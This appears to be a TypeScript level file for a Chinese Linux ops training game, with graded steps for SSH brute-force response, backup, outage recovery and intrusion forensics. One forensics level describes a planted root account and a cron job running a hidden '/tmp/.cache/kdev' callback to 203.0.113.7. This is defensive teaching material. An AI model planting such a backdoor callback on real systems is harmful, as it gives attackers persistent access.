    { id: "make-notes", title: "🟡 第六步：建自己的巡检笔记目录", prompt: "以后每天巡检都要记一笔。在家目录建一个 notes 目录，作为你的值班笔记本。", check: "命令静默，ls 能看到 notes/", hint: "mkdir -p notes", command: "mkdir -p notes", action: "mkdir", outcome: { kind: "dir" as const, path: "notes" } },
    { id: "first-log", title: "🟢 第七步：写下第一天值班记录", prompt: "第一天的记录现在就写：用重定向把 first-day-on-call 写进 notes/day1.md。", check: "notes/day1.md 存在且内容为 first-day-on-call", hint: "echo first-day-on-call > notes/day1.md", command: "echo first-day-on-call > notes/day1.md", action: "redirect", outcome: { kind: "file" as const, path: "notes/day1.md", contains: "first-day-on-call" } },
  ]},
  { id: 32, title: "网站被扫了", subtitle: "🔓 下午四点，安全组发来消息：「检测到境外 IP 正在爆破你们服务器的 SSH。」你手心发凉 —— 这台机器上有全公司的订单数据。", difficulty: 3, icon: "🛡", steps: [
    { id: "grep-failed", title: "🔵 第一步：翻出爆破痕迹", prompt: "SSH 的登录记录都在 /var/log/auth.log。用 grep 把带 Failed 的记录全部揪出来，看清攻击者是谁、试了多少次。", check: "命中 4 行 Failed password，来源 IP 都是 203.0.113.7", hint: "grep Failed /var/log/auth.log", command: "grep Failed /var/log/auth.log", action: "grep", outcome: {"kind":"output","contains":["Failed password","203.0.113.7"],"lines":4} },
    { id: "tail-auth", title: "🔵 第二步：攻击还在继续吗", prompt: "看 auth.log 的最后 3 行，判断攻击是已经停了，还是正在进行 —— 这决定你要多急。", check: "最后 3 行都是失败记录，攻击刚刚才发生", hint: "tail -n 3 /var/log/auth.log", command: "tail -n 3 /var/log/auth.log", action: "tail", outcome: {"kind":"output","contains":["Failed password for root","203.0.113.7"]} },
    { id: "su-root", title: "🔴 第三步：提权到 root", prompt: "加固系统需要超级用户权限。切换到 root，出现密码提示时输入课程密码。", check: "提示符从 $ 变成 #，whoami 显示 root", hint: "su", command: "su", action: "su", outcome: { kind: "user" as const, name: "root" } },
    { id: "lock-shadow", title: "🔴 第四步：锁死密码文件", prompt: "以 root 身份把 /etc/shadow（全机的密码哈希都存在这里）的权限收紧到只有 root 能读写。", check: "命令静默，/etc/shadow 的权限位变成 -rw-------", hint: "chmod 600 /etc/shadow", command: "chmod 600 /etc/shadow", action: "chmod", outcome: { kind: "perm" as const, path: "/etc/shadow", mode: "-rw-------" } },
    { id: "verify-shadow", title: "🟢 第五步：确认权限锁紧了", prompt: "再看一眼权限位，确认其他用户和用户组都被挡在外面。", check: "输出行以 -rw------- 开头", hint: "ls -l /etc/shadow", command: "ls -l /etc/shadow", action: "ls-long", outcome: {"kind":"output","contains":"-rw-------"} },
    { id: "exit-root", title: "🔵 第六步：干完活马上退回普通身份", prompt: "长期挂在 root 上是最危险的习惯。用 exit 回到 student。", check: "提示符变回 $，whoami 显示 student", hint: "exit", command: "exit", action: "exit", outcome: { kind: "user" as const, name: "student" } },
    { id: "keep-evidence", title: "🟡 第七步：把证据留档", prompt: "安全事件必须留证据。把 auth.log 拷一份到家目录，命名为 incident-20260910.log 交给安全组。", check: "家目录里出现 incident-20260910.log，内容和 auth.log 一致", hint: "cp /var/log/auth.log incident-20260910.log", command: "cp /var/log/auth.log incident-20260910.log", action: "cp", outcome: { kind: "file" as const, path: "incident-20260910.log", contains: "Failed password" } },
  ]},
  { id: 33, title: "数据迁移", subtitle: "📦 老服务器下周一就下线，老板只说了一句：「数据一根毛都不能丢。」给你的迁移窗口只有 30 分钟。", difficulty: 3, icon: "📦", steps: [
    { id: "tar-home", title: "🔴 第一步：先打包用户数据", prompt: "用户数据最要紧。把整个 /home/student 打包压缩成 /tmp/home-backup.tar.gz。", check: "生成 /tmp/home-backup.tar.gz，过程中逐行列出了被打包的路径", hint: "tar -zcvf /tmp/home-backup.tar.gz /home/student", command: "tar -zcvf /tmp/home-backup.tar.gz /home/student", action: "tar-create", outcome: { kind: "all" as const, of: [{ kind: "file", path: "/tmp/home-backup.tar.gz" }, { kind: "output", contains: ["/home/student/documents/notes.txt", "/home/student/.bashrc"] }] } },
    { id: "tar-etc", title: "🔴 第二步：配置也一起带走", prompt: "光有数据不够，配置才是让服务活起来的东西。把 /etc 打包成 /tmp/etc-backup.tar.gz。", check: "生成 /tmp/etc-backup.tar.gz，过程中列出了 /etc 下的配置文件", hint: "tar -zcvf /tmp/etc-backup.tar.gz /etc", command: "tar -zcvf /tmp/etc-backup.tar.gz /etc", action: "tar-create", outcome: { kind: "all" as const, of: [{ kind: "file", path: "/tmp/etc-backup.tar.gz" }, { kind: "output", contains: ["/etc/nginx/nginx.conf", "/etc/passwd"] }] } },
    { id: "ls-tmp", title: "🔵 第三步：确认两个包都在", prompt: "用 ls -lh 看 /tmp，确认两个压缩包都躺在那儿，顺便瞄一眼体积对不对。", check: "输出里同时有 home-backup.tar.gz 和 etc-backup.tar.gz", hint: "ls -lh /tmp", command: "ls -lh /tmp", action: "ls-long", outcome: {"kind":"output","contains":["home-backup.tar.gz","etc-backup.tar.gz"]}, },
    { id: "verify-extract", title: "🟢 第四步：试恢复 —— 解不开的包等于没备份", prompt: "备份最大的坑是「备份了，但恢复不了」。把 home-backup.tar.gz 解压到 /tmp 验证一遍。", check: "解压过程中列出 /home/student/documents/notes.txt 等原始路径", hint: "tar -zxvf /tmp/home-backup.tar.gz -C /tmp", command: "tar -zxvf /tmp/home-backup.tar.gz -C /tmp", action: "tar-extract", outcome: {"kind":"output","contains":"/home/student/documents/notes.txt"}, },
    { id: "mkdir-archive", title: "🟡 第五步：建交接目录", prompt: "在家目录建一个 archive 目录，专门放要交接给下一位运维的包。", check: "命令静默，ls 能看到 archive/", hint: "mkdir -p archive", command: "mkdir -p archive", action: "mkdir", outcome: { kind: "dir" as const, path: "archive" } },
    { id: "mv-bundle", title: "🟡 第六步：把包挪进交接目录", prompt: "把刚打好的 home-backup.tar.gz 从 /tmp 移进 archive/，别和系统临时文件混在一起。", check: "archive/home-backup.tar.gz 存在，/tmp 下那份已经不在", hint: "mv /tmp/home-backup.tar.gz archive/", command: "mv /tmp/home-backup.tar.gz archive/", action: "mv", outcome: { kind: "all" as const, of: [{ kind: "file", path: "archive/home-backup.tar.gz" }, { kind: "file-gone", path: "/tmp/home-backup.tar.gz" }] } },
    { id: "final-check", title: "🟢 第七步：交班前的最后一眼", prompt: "列出 archive 目录，确认要交接的东西一个不少。", check: "输出里能看到 home-backup.tar.gz 和它的体积", hint: "ls -lh archive", command: "ls -lh archive", action: "ls-long", outcome: {"kind":"output","contains":"home-backup.tar.gz"}, },
  ]},
  { id: 34, title: "大促雪崩", subtitle: "⚡ 双十一零点，流量瞬间涨了十倍，监控大屏一片红。老板就站在你身后问：「几分钟能恢复？」", difficulty: 4, icon: "⚡", steps: [
    { id: "uptime", title: "🔵 第一步：先看整机压力", prompt: "别急着敲重启。先看这台机器开机多久、平均负载多少 —— 判断它是不是已经被压垮了。", check: "输出里能看到 load average 和三个负载数字", hint: "uptime", command: "uptime", action: "uptime", outcome: {"kind":"output","contains":["load average","up "]}, },
    { id: "ps-cpu", title: "🟡 第二步：找出吃 CPU 的进程", prompt: "按 CPU 占用从高到低看进程排行，锁定是谁在吃掉这颗 CPU。", check: "进程表按 CPU 占用排序，能看到每个进程的 %CPU 和 COMMAND", hint: "ps aux --sort=-%cpu", command: "ps aux --sort=-%cpu", action: "ps", outcome: {"kind":"output","contains":["%CPU","COMMAND"]}, },
    { id: "free-check", title: "🟡 第三步：看内存还剩多少", prompt: "内存也可能是压垮服务的最后一根稻草。看还剩多少可用内存，以及 swap 有没有被动用。", check: "输出里能看到 Mem 和 Swap 两行，available 还有几个 G", hint: "free -h", command: "free -h", action: "free", outcome: {"kind":"output","contains":["Mem:","Swap:","available"]}, },
    { id: "svc-check", title: "🔴 第四步：看 Web 服务是死是活", prompt: "用户已经打不开页面了。先确认 nginx 服务当前的状态。", check: "状态显示 inactive (dead) —— 服务确实挂了", hint: "systemctl status nginx", command: "systemctl status nginx", action: "service-status", outcome: {"kind":"output","contains":["nginx.service","Active:"]}, },
    { id: "svc-restart", title: "🔴 第五步：把 nginx 拉起来", prompt: "服务挂了就重启它。这一步要 root 权限，用 sudo 执行。", check: "命令返回后服务状态变成 active (running)", hint: "sudo systemctl restart nginx", command: "sudo systemctl restart nginx", action: "service-start", outcome: { kind: "service" as const, name: "nginx", status: "Running" } },
    { id: "ps-verify", title: "🟢 第六步：确认进程真的回来了", prompt: "服务状态说 running 还不够，用管道在进程表里确认 nginx 的 master / worker 进程真的存在。", check: "输出里能看到 nginx: master process 和 nginx: worker process", hint: "ps aux | grep nginx", command: "ps aux | grep nginx", action: "pipe-grep", outcome: {"kind":"output","contains":["nginx: master process","nginx: worker process"]}, },
    { id: "ss-verify", title: "🟢 第七步：确认端口在对外服务", prompt: "最后确认一件事：80 端口处于 LISTEN 状态。端口听着，才叫服务真的回来了。", check: "输出里能看到 0.0.0.0:80 处于 LISTEN，进程是 nginx", hint: "ss -tulnp", command: "ss -tulnp", action: "ss-listen", outcome: { kind: "all" as const, of: [{ kind: "service", name: "nginx", status: "Running" }, { kind: "output", contains: ["0.0.0.0:80", "LISTEN"] }] } },
  ]},
  { id: 35, title: "磁盘告急", subtitle: "💥 凌晨两点，手机在床头炸响：「磁盘使用率 95%，日志写不进去了，订单系统开始报错。」你摸黑爬起来打开电脑。", difficulty: 4, icon: "💥", steps: [
    { id: "df-check", title: "🚨 第一步：确认哪块分区告急", prompt: "告警说磁盘要满了，先确认到底是哪块分区、用了多少。", check: "表格里能看到 /data 分区的使用率在 90% 上下", hint: "df -h", command: "df -h", action: "df", outcome: {"kind":"output","contains":["Filesystem","/data","90%"]}, },
    { id: "find-huge", title: "🚨 第二步：揪出超过 100MB 的大文件", prompt: "找出 /var 下体积超过 100MB 的文件 —— 吃掉磁盘的元凶通常就藏在日志和内核转储里。", check: "列出一条体积超过 100M 的文件路径", hint: "find /var -size +100M", command: "find /var -size +100M", action: "find", outcome: {"kind":"output","contains":"system.journal"}, },
    { id: "ls-journal", title: "🔵 第三步：看清它到底有多大", prompt: "用 ls -lh 看 /var/log/journal 里文件的真实体积，确认它就是那个大户。", check: "输出里 system.journal 占到了 1G 以上", hint: "ls -lh /var/log/journal", command: "ls -lh /var/log/journal", action: "ls-long", outcome: {"kind":"output","contains":["system.journal","1.2G"]}, },
    { id: "tar-journal", title: "🟡 第四步：先归档，再谈清理", prompt: "老规矩：动清理之前先留一份。把 journal 目录打包到 /tmp —— 别直接删，出了事还能翻。", check: "生成 /tmp/journal-backup.tar.gz", hint: "tar -zcvf /tmp/journal-backup.tar.gz /var/log/journal", command: "tar -zcvf /tmp/journal-backup.tar.gz /var/log/journal", action: "tar-create", outcome: { kind: "file" as const, path: "/tmp/journal-backup.tar.gz" } },
    { id: "verify-archive", title: "🟢 第五步：确认归档包在手上", prompt: "确认打包真的生成了、体积正常，再往下走下一步。", check: "输出里能看到 journal-backup.tar.gz 和它的体积", hint: "ls -lh /tmp/journal-backup.tar.gz", command: "ls -lh /tmp/journal-backup.tar.gz", action: "ls-long", outcome: {"kind":"output","contains":"journal-backup.tar.gz"}, },
    { id: "cron-clean", title: "🟢 第六步：加一条自动巡检", prompt: "收尾：加一条每天凌晨 4 点跑的巡检，让系统自己看一眼磁盘，别等到凌晨两点再被电话叫醒（按 i 进插入模式敲这一行，Esc 后 :wq 安装）。", check: "输出 crontab: installing new crontab，计划表里出现 0 4 * * * 那一行", hint: "crontab -e，插入模式敲：0 4 * * * /usr/local/bin/disk-check.sh", command: "crontab -e", action: "vim", vimAppend: "0 4 * * * /usr/local/bin/disk-check.sh", outcome: {"kind":"output","contains":"installing new crontab"}, },
  ]},
  { id: 36, title: "毕业考核：深夜救援", subtitle: "🏆 今晚值班的只有你。告警响起：网站打不开、服务挂了、日志在刷错误。从发现到恢复，再到写出一份能交班的事故报告 —— 全靠你一个人。", difficulty: 5, icon: "🏆", steps: [
    { id: "svc-check", title: "🚨 第一步：确认服务死没死", prompt: "用户报「网站打不开」。第一件事永远是：看 nginx 服务的状态，别靠猜。", check: "状态显示 inactive (dead) —— 服务确实挂了", hint: "systemctl status nginx", command: "systemctl status nginx", action: "service-status", outcome: {"kind":"output","contains":["nginx.service","Active:"]}, },
    { id: "svc-restart", title: "🚨 第二步：把服务拉起来", prompt: "确认挂了就立刻重启。这一步要 root 权限，用 sudo 执行。", check: "命令返回后服务状态变成 active (running)", hint: "sudo systemctl restart nginx", command: "sudo systemctl restart nginx", action: "service-start", outcome: { kind: "service" as const, name: "nginx", status: "Running" } },
    { id: "ps-verify", title: "🟡 第三步：确认进程真的回来了", prompt: "服务状态只是一句话，进程才是事实。用 ps 加管道确认 nginx 进程在跑。", check: "输出里能看到 nginx: master process 和 nginx: worker process", hint: "ps aux | grep nginx", command: "ps aux | grep nginx", action: "pipe-grep", outcome: {"kind":"output","contains":["nginx: master process","nginx: worker process"]}, },
    { id: "log-root-cause", title: "🟡 第四步：翻日志找根因", prompt: "服务起来不等于事情结束。用 tail 看 /var/log/nginx/error.log 的最后 10 行，弄清它刚才为什么挂。", check: "末尾能看到 [error] 和具体的失败原因（如 connect() failed）", hint: "tail -n 10 /var/log/nginx/error.log", command: "tail -n 10 /var/log/nginx/error.log", action: "tail", outcome: {"kind":"output","contains":["[error]","connect() failed"]}, },
    { id: "mkdir-incident", title: "🟡 第五步：建事故档案目录", prompt: "值班的规矩：每一次故障都要留档。在家目录建一个 incident 目录。", check: "命令静默，ls 能看到 incident/", hint: "mkdir -p incident", command: "mkdir -p incident", action: "mkdir", outcome: { kind: "dir" as const, path: "incident" } },
    { id: "save-evidence", title: "🟡 第六步：把报错留档", prompt: "把 error.log 里所有带 error 的行导出成 incident/errors.log（用 > 重定向）。", check: "生成 incident/errors.log，内容里带 [error] 行", hint: "grep error /var/log/nginx/error.log > incident/errors.log", command: "grep error /var/log/nginx/error.log > incident/errors.log", action: "redirect", outcome: { kind: "file" as const, path: "incident/errors.log", contains: "[error]" } },
    { id: "write-report", title: "🟢 第七步：写下结案结论", prompt: "往 incident/summary.txt 里写入一句结案结论：incident-closed。", check: "incident/summary.txt 存在且内容为 incident-closed", hint: "echo incident-closed > incident/summary.txt", command: "echo incident-closed > incident/summary.txt", action: "redirect", outcome: { kind: "file" as const, path: "incident/summary.txt", contains: "incident-closed" } },
    { id: "ls-incident", title: "🟢 第八步：清点档案，准备交班", prompt: "列出 incident 目录，确认证据和结论都在，可以交接了。", check: "输出里同时有 errors.log 和 summary.txt", hint: "ls -lh incident", command: "ls -lh incident", action: "ls-long", outcome: {"kind":"output","contains":["errors.log","summary.txt"]}, },
    { id: "cron-auto", title: "🟢 第九步：加自动巡检，别让事故重演", prompt: "最后一步：加一条每 10 分钟跑一次的巡检，让系统自己盯着服务，下次在用户之前发现问题（按 i 进插入模式敲这一行，Esc 后 :wq 安装）。", check: "输出 crontab: installing new crontab，计划表里出现 */10 * * * * 那一行", hint: "crontab -e，插入模式敲：*/10 * * * * /usr/local/bin/health-check.sh", command: "crontab -e", action: "vim", vimAppend: "*/10 * * * * /usr/local/bin/health-check.sh", outcome: {"kind":"output","contains":"installing new crontab"}, },
  ]},

  // ── Phase 7: 生产级大题 (37-40) ──
  // 这四关不是「练习单个命令」，是「整台机器交给你」：每道题都有自己的开场世界
  // （业务目录、挂载表、入侵痕迹），由 seedQuestState 按关卡种进来。
  // 步骤长、链路深，但判分依旧只看结果 —— 拦得住事故就算过关，不在乎你用哪条命令。
  { id: 37, title: "零点停摆：支付链路雪崩", subtitle: "💳 00:07，大促开场第七分钟，支付成功率从 99.98% 掉到 3%。监控大屏一片红，CTO 在群里 @ 了你，客服电话已经打爆。这家公司的现金流，此刻就压在你手里。", difficulty: 5, icon: "💳", steps: [
    { id: "df-srv", title: "🚨 第一步：先看磁盘，别急着重启", prompt: "支付全挂的第一嫌疑人永远是磁盘：业务盘写满，数据库连不上，所有服务都会假装是自己挂了。先看每块盘的容量和使用率。", check: "看到 /srv 这块业务盘使用率 98%，可用空间只剩 2G 左右", hint: "df -h", command: "df -h", action: "df", outcome: {"kind":"output","contains":["Filesystem","/srv","98%"]} },
    { id: "find-hog", title: "🚨 第二步：把吃盘的元凶揪出来", prompt: "200G 的业务盘用掉了 196G。在 /srv 下面找出超过 1G 的文件，看看是谁把盘吃干净的。", check: "列出一个超过 1G 的文件：/srv/payment/trace.log", hint: "find /srv -size +1G", command: "find /srv -size +1G", action: "find", outcome: {"kind":"output","contains":"trace.log"} },
    { id: "ls-payment", title: "🔵 第三步：看清现场", prompt: "用长格式列出 /srv/payment，连隐藏文件一起看（密钥文件是点开头的，漏了它们就看不出问题）：确认那个吃盘文件的真实体积，同时留意有没有权限明显不对的文件 —— 生产密钥不该人人可读。", check: "trace.log 占 3.4G；.env 的权限是 -rw-r--r--，所有人都能读", hint: "ls -lah /srv/payment", command: "ls -lah /srv/payment", action: "ls-long", outcome: {"kind":"output","contains":["trace.log","3.4G",".env"]} },
    { id: "tail-applog", title: "🚨 第四步：读应用的遗言", prompt: "应用崩溃前一定把原因写进了日志。把 /srv/payment/app.log 的最后 20 行读完，找出真正的故障点 —— 磁盘只是症状，不是病因。", check: "末尾能看到 ERROR 行，写着 db pool exhausted（连接池耗尽）和 DB timeout", hint: "tail -n 20 /srv/payment/app.log", command: "tail -n 20 /srv/payment/app.log", action: "tail", outcome: {"kind":"output","contains":["pool exhausted","ERROR"]} },
    { id: "grep-gateway", title: "🔵 第五步：从网关侧交叉验证", prompt: "应用说数据库超时，网关那边看到的是什么？在 /srv/payment/gateway.log 里把所有 502 挑出来 —— 两边的证据要对得上，才能排除是网关自己的问题。", check: "命中多行 502，upstream 都是 payment-api", hint: "grep 502 /srv/payment/gateway.log", command: "grep 502 /srv/payment/gateway.log", action: "grep", outcome: {"kind":"output","contains":["502","payment-api"]} },
    { id: "svc-status", title: "🔴 第六步：确认入口是死是活", prompt: "后端要恢复，首先得有入口。看一眼 nginx 服务状态 —— 刚才磁盘写满时它大概率已经被打死了。", check: "状态显示 inactive (dead)，服务确实挂了", hint: "systemctl status nginx", command: "systemctl status nginx", action: "service-status", outcome: {"kind":"output","contains":["nginx.service","Active:"]} },
    { id: "svc-restart", title: "🔴 第七步：把入口拉起来", prompt: "确认它挂了就立刻重启（这一步要 root 权限）。", check: "命令返回后服务状态变成 active (running)", hint: "sudo systemctl restart nginx", command: "sudo systemctl restart nginx", action: "service-start", outcome: { kind: "service" as const, name: "nginx", status: "Running" } },
    { id: "ps-verify", title: "🟡 第八步：进程才是事实", prompt: "服务状态只是一句话，用进程表确认 nginx 的 master / worker 真的回来了。", check: "输出里能看到 nginx: master process 和 nginx: worker process", hint: "ps aux | grep nginx", command: "ps aux | grep nginx", action: "pipe-grep", outcome: {"kind":"output","contains":["nginx: master process","nginx: worker process"]} },
    { id: "ss-verify", title: "🟡 第九步：端口听着才算真的活了", prompt: "最后确认 80 端口处于 LISTEN 状态 —— 端口没听，用户还是打不开页面。", check: "输出里能看到 0.0.0.0:80 处于 LISTEN", hint: "ss -tulnp", command: "ss -tulnp", action: "ss-listen", outcome: { kind: "all" as const, of: [{ kind: "service", name: "nginx", status: "Running" }, { kind: "output", contains: ["0.0.0.0:80", "LISTEN"] }] } },
    { id: "lock-env", title: "🔴 第十步：趁抢修把密钥锁上", prompt: "刚才看到 .env 是所有人可读的，里面装着数据库口令和签名密钥。把它收紧到只有属主能读写 —— 文件属于 root，要 sudo。", check: "命令静默；ls -l 看到 .env 权限变成 -rw-------", hint: "sudo chmod 600 /srv/payment/.env", command: "sudo chmod 600 /srv/payment/.env", action: "chmod", outcome: { kind: "perm" as const, path: "/srv/payment/.env", mode: "-rw-------" } },
    { id: "mkdir-archive", title: "🔵 第十一步：给现场日志找块干净的地", prompt: "那块 3.4G 的 trace 必须挪走。先在业务盘上建交接目录 /srv/archive（/srv 属于 root，要 sudo）。", check: "命令静默，ls /srv 能看到 archive/", hint: "sudo mkdir -p /srv/archive", command: "sudo mkdir -p /srv/archive", action: "mkdir", outcome: { kind: "dir" as const, path: "/srv/archive" } },
    { id: "mount-ssd", title: "🔴 第十二步：把备用 SSD 挂上去", prompt: "仓库里有一块 500G 的备用 SSD（设备 /dev/sde1）。把它挂到 /srv/archive，给现场日志一个落脚的地方。", check: "命令静默；df -h 里能看到 /srv/archive 挂的是 /dev/sde1", hint: "sudo mount /dev/sde1 /srv/archive", command: "sudo mount /dev/sde1 /srv/archive", action: "mount", outcome: { kind: "mounted" as const, path: "/srv/archive", device: "/dev/sde1" } },
    { id: "move-trace", title: "🟡 第十三步：挪走现场日志，但绝对不删", prompt: "抢修最忌讳删证据。把 trace.log 整个移到 /srv/archive/ 下面 —— 空间腾出来了，证据还留着。", check: "文件出现在 /srv/archive/trace.log，/srv/payment 下面已经没有了", hint: "sudo mv /srv/payment/trace.log /srv/archive/", command: "sudo mv /srv/payment/trace.log /srv/archive/", action: "mv", outcome: { kind: "all" as const, of: [{ kind: "file", path: "/srv/archive/trace.log" }, { kind: "file-gone", path: "/srv/payment/trace.log" }] } },
    { id: "df-after", title: "🟢 第十四步：确认空间真的回来了", prompt: "再看一次磁盘表：新盘挂上了没有、业务盘还是不是告急状态。", check: "输出里能看到 /srv/archive 这个挂载点（新盘使用率 1%）", hint: "df -h", command: "df -h", action: "df", outcome: {"kind":"output","contains":["/srv/archive","1%"]} },
    { id: "fstab-persist", title: "🔴 第十五步：别让它在重启后消失", prompt: "手工 mount 重启就没了。用 sudo vim 打开 /etc/fstab，在文件末尾追加一行开机挂载：/dev/sde1 /srv/archive ext4 defaults 0 2（按 i 进插入模式敲这一行，Esc 后 :wq 保存退出）。", check: "/etc/fstab 里出现 /dev/sde1 /srv/archive 这一行", hint: "sudo vim /etc/fstab，插入模式敲：/dev/sde1 /srv/archive ext4 defaults 0 2", command: "sudo vim /etc/fstab", action: "vim", vimAppend: "/dev/sde1 /srv/archive ext4 defaults 0 2", outcome: { kind: "file" as const, path: "/etc/fstab", contains: "/dev/sde1 /srv/archive" } },
    { id: "incident-dir", title: "🟡 第十六步：开一份事故档案", prompt: "P1 事故必须留档，明天复盘要拿它说话。在家目录建一个 incident 目录。", check: "命令静默，ls 能看到 incident/", hint: "mkdir -p incident", command: "mkdir -p incident", action: "mkdir", outcome: { kind: "dir" as const, path: "incident" } },
    { id: "write-report", title: "🟡 第十七步：写下结案结论", prompt: "往 incident/20260911-payment.md 里写一句结案结论：payment-outage-resolved。", check: "文件内容为 payment-outage-resolved", hint: "echo payment-outage-resolved > incident/20260911-payment.md", command: "echo payment-outage-resolved > incident/20260911-payment.md", action: "redirect", outcome: { kind: "file" as const, path: "incident/20260911-payment.md", contains: "payment-outage-resolved" } },
    { id: "cron-watch", title: "🟢 第十八步：让它自己盯着自己", prompt: "收尾：加一条每 5 分钟跑一次的巡检，让磁盘和支付服务在用户报障之前就被发现（按 i 进插入模式敲这一行，Esc 后 :wq 安装）。", check: "输出 crontab: installing new crontab，计划表里出现 */5 * * * * 那一行", hint: "crontab -e，插入模式敲：*/5 * * * * /usr/local/bin/alert-check.sh", command: "crontab -e", action: "vim", vimAppend: "*/5 * * * * /usr/local/bin/alert-check.sh", outcome: {"kind":"output","contains":"installing new crontab"} },
  ]},
  { id: 38, title: "取证：这台机器已经被人摸过", subtitle: "🕵 安全组的邮件只有一句话：「检测到境外 IP 正在爆破你们服务器的 SSH。」你翻完日志，手指停在屏幕上 —— 爆破记录中间，夹着一条成功的登录。这台机器上跑着全公司的订单库。", difficulty: 5, icon: "🕵", steps: [
    { id: "grep-failed", title: "🚨 第一步：先看攻击的规模", prompt: "别一上来就改配置。先在 /var/log/auth.log 里把带 Failed 的记录全部揪出来，看清攻击来自哪里、试了多少次。", check: "命中多行 Failed password，来源 IP 都是 203.0.113.7", hint: "grep Failed /var/log/auth.log", command: "grep Failed /var/log/auth.log", action: "grep", outcome: {"kind":"output","contains":["Failed password","203.0.113.7"]} },
    { id: "grep-accepted", title: "🚨 第二步：失败是常态，成功才要命", prompt: "再次搜索这份日志，这次只找 Accepted 的行。爆破日志里只要出现一条成功登录，性质就从「有人在敲门」变成「人已经进来了」。", check: "命中一条 Accepted password for root from 203.0.113.7 —— 攻击者已经拿到过 root", hint: "grep Accepted /var/log/auth.log", command: "grep Accepted /var/log/auth.log", action: "grep", outcome: {"kind":"output","contains":["Accepted password for root","203.0.113.7"]} },
    { id: "grep-uid0", title: "🚨 第三步：揪出隐藏的超级用户", prompt: "攻进来之后的第一件事通常是留一个自己的账号。在 /etc/passwd 里搜第三、四列都是 0 的行 —— 正常机器上只该有 root 一个。", check: "命中两行：root，以及一个伪装成客服号的 support", hint: "grep ':0:0:' /etc/passwd", command: "grep ':0:0:' /etc/passwd", action: "grep", outcome: {"kind":"output","contains":"support:x:0:0:"} },
    { id: "cat-cron", title: "🚨 第四步：检查系统级定时任务", prompt: "后门账号留着是为了能回来，回来靠的是定时任务。读 /etc/cron.d/system-update —— 名字看着像系统更新，内容不一定。", check: "能看到每十分钟执行一次 /tmp/.cache/kdev --server 203.0.113.7", hint: "cat /etc/cron.d/system-update", command: "cat /etc/cron.d/system-update", action: "cat", outcome: {"kind":"output","contains":["/tmp/.cache/kdev","203.0.113.7"]} },
    { id: "ls-tmp-hidden", title: "🔵 第五步：找脚本本体藏在哪", prompt: "回连脚本一般丢在 /tmp。用 ls 看全部内容（含隐藏文件）—— 藏东西的人一定会用点开头的名字。", check: "输出里出现 .cache 目录", hint: "ls -a /tmp", command: "ls -a /tmp", action: "ls", outcome: {"kind":"output","contains":".cache"} },
    { id: "cat-backdoor", title: "🚨 第六步：读懂后门脚本", prompt: "读 /tmp/.cache/kdev，弄清楚它干了什么、连的是谁 —— 这是要写进报告的取证结论。", check: "脚本里能看到回连地址 203.0.113.7", hint: "cat /tmp/.cache/kdev", command: "cat /tmp/.cache/kdev", action: "cat", outcome: {"kind":"output","contains":"203.0.113.7"} },
    { id: "su-root", title: "🔴 第七步：提权，准备清理现场", prompt: "后门文件和系统级 cron 都归 root，清理必须用超级用户。切换到 root，出现密码提示时输入课程密码。", check: "提示符从 $ 变成 #，whoami 显示 root", hint: "su", command: "su", action: "su", outcome: { kind: "user" as const, name: "root" } },
    { id: "rm-cron", title: "🔴 第八步：先掐断回连", prompt: "先断它的退路：删掉 /etc/cron.d/system-update，让后门失去定时复活的能力。", check: "命令静默，ls /etc/cron.d/ 里已经没有 system-update", hint: "rm /etc/cron.d/system-update", command: "rm /etc/cron.d/system-update", action: "rm", outcome: { kind: "file-gone" as const, path: "/etc/cron.d/system-update" } },
    { id: "rm-backdoor", title: "🔴 第九步：删掉后门本体", prompt: "把 /tmp/.cache 整个目录一起删掉（目录要加 -r）。", check: "命令静默，ls -a /tmp 里不再有 .cache", hint: "rm -rf /tmp/.cache", command: "rm -rf /tmp/.cache", action: "rm", outcome: { kind: "file-gone" as const, path: "/tmp/.cache" } },
    { id: "harden-ssh", title: "🔴 第十步：堵住进来的那道门", prompt: "攻击者是用 root + 密码登进来的。用 vim 打开 /etc/ssh/sshd_config.d/99-hardening.conf，在文件里加上一行 PermitRootLogin no，然后保存退出。", check: "文件里出现 PermitRootLogin no", hint: "vim /etc/ssh/sshd_config.d/99-hardening.conf，插入模式敲：PermitRootLogin no", command: "vim /etc/ssh/sshd_config.d/99-hardening.conf", action: "vim", vimAppend: "PermitRootLogin no", outcome: { kind: "file" as const, path: "/etc/ssh/sshd_config.d/99-hardening.conf", contains: "PermitRootLogin no" } },
    { id: "evidence-tar", title: "🟡 第十一步：把证据打包存好", prompt: "取证第一原则：先留证再清理。把 /var/log/auth.log 打包成 /root/forensics-20260911.tar.gz。", check: "生成 /root/forensics-20260911.tar.gz，打包清单里出现 auth.log", hint: "tar -zcvf /root/forensics-20260911.tar.gz /var/log/auth.log", command: "tar -zcvf /root/forensics-20260911.tar.gz /var/log/auth.log", action: "tar-create", outcome: { kind: "all" as const, of: [{ kind: "file", path: "/root/forensics-20260911.tar.gz" }, { kind: "output", contains: "/var/log/auth.log" }] } },
    { id: "exit-root", title: "🔵 第十二步：干完活立刻退回普通身份", prompt: "长期挂在 root 上是最危险的坏习惯。用 exit 回到 student。", check: "提示符变回 $，whoami 显示 student", hint: "exit", command: "exit", action: "exit", outcome: { kind: "user" as const, name: "student" } },
    { id: "forensics-dir", title: "🟡 第十三步：建取证档案目录", prompt: "在家目录建一个 forensics 目录，结论和证据都放这里。", check: "命令静默，ls 能看到 forensics/", hint: "mkdir -p forensics", command: "mkdir -p forensics", action: "mkdir", outcome: { kind: "dir" as const, path: "forensics" } },
    { id: "backdoor-evidence", title: "🟡 第十四步：把后门账号留成证据", prompt: "后门账号 support 你自己先别删（要等安全组统一处置），但必须留档：把 /etc/passwd 里和它有关的那一行导出到 forensics/backdoor-account.txt。", check: "生成 forensics/backdoor-account.txt，内容里有 support:x:0:0:", hint: "grep support /etc/passwd > forensics/backdoor-account.txt", command: "grep support /etc/passwd > forensics/backdoor-account.txt", action: "redirect", outcome: { kind: "file" as const, path: "forensics/backdoor-account.txt", contains: "support:x:0:0:" } },
    { id: "write-conclusion", title: "🟢 第十五步：写下取证结论", prompt: "往 forensics/conclusion.txt 里写一句结论：breach-contained。", check: "文件内容为 breach-contained", hint: "echo breach-contained > forensics/conclusion.txt", command: "echo breach-contained > forensics/conclusion.txt", action: "redirect", outcome: { kind: "file" as const, path: "forensics/conclusion.txt", contains: "breach-contained" } },
